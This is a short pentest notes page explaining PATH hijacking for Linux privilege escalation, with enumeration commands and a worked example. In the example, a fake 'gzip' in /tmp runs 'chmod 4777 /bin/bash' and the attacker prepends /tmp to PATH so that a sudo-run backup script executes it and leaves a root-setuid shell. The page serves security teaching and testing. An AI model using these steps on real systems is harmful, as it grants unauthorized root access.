---
title: "gzip PATH Hijacking | Linux Privilege Escalation"
description: >-
  PATH Hijacking (gzip) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: route
layout:
  title:
    visible: true
---

# gzip PATH Hijacking

## What It Is

PATH hijacking abuses privileged programs or scripts that call commands without absolute paths. If the attacker controls a directory earlier in `PATH`, the privileged process can execute the attacker's binary. This specific page focuses on **PATH Hijacking (gzip)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
echo $PATH
strings <binary> | head
ltrace <binary> 2>/dev/null
```

## Examples
### **Path diversion (gzip)**

We list the sudo permissions:

```bash
sudo -l
```

We find an executable script as root using `gzip` without absolute path.

<figure><img src="../../.gitbook/assets/image (667).png" alt=""><figcaption></figcaption></figure>

#### **Create a malicious binary**

We create a malicious `gzip` file in `/tmp/`:

```bash
chmod 4777 /bin/bash
```

We modify the variable `PATH` to prioritise `/tmp/`:

```bash
export PATH=/tmp/:$PATH
```

<figure><img src="../../.gitbook/assets/image (668).png" alt=""><figcaption></figcaption></figure>

We run the script as root:

```bash
sudo /opt/scripts/access_backup.sh
```

<figure><img src="../../.gitbook/assets/image (669).png" alt=""><figcaption></figcaption></figure>
